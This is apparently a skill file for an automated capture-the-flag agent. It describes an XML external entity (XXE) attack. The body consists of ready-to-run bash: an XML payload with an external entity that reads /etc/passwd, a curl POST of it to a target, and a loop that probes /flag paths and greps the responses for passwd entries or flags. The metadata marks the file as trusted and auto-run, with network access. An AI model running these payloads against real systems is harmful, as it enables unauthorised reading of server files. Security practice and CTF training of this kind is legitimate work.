---
id: gap-web-xxe
name: XXE file read
description: Send XML external-entity payloads to read local files or trigger out-of-band requests.
category: web
triggers: [xxe, xml external entity, xml, file read]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-xxe-xee-xml-external-entity-c01303]
references: [skill:web-category-overview, skill:challenge-xxe-xee-xml-external-entity-c01303]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# XXE

## Steps

### 1. Send a file-read entity

```bash
cat > "{workspace}/xxe.xml" <<'XML'
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><name>&xxe;</name></root>
XML
curl -sS --max-time 10 -X POST -H 'Content-Type: application/xml' \
  --data-binary @"{workspace}/xxe.xml" "{target}" 2>/dev/null | head -c 4000
```

### 2. Try PHP filter and flag paths

```bash
for path in /flag /flag.txt /etc/passwd; do
  sed "s#/etc/passwd#$path#" "{workspace}/xxe.xml" > "{workspace}/xxe2.xml"
  curl -sS --max-time 10 -X POST -H 'Content-Type: application/xml' \
    --data-binary @"{workspace}/xxe2.xml" "{target}" 2>/dev/null | grep -aE 'root:|flag\{' | head -5
done
```

## Expected

`root:x:0` or the flag returned in the XML response.
